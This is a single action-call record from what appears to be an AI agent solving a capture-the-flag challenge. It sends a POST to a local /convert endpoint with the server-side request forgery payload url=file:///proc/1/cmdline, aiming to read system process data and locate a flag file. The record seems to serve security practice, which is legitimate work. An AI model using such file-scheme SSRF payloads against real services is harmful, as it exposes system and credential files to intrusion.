# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 读取/proc/1/cmdline确认应用入口路径以定位flag文件位置

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to next path if 302","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=file:///proc/1/cmdline","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32838/convert"},"human_readable_thought":"读取/proc/1/cmdline确认应用入口路径以定位flag文件位置","identifier":"ssrf_read_proc_cmdline","next_movements":[{"id":"ssrf_flag_correct_batch","op":"doing"}]}
```

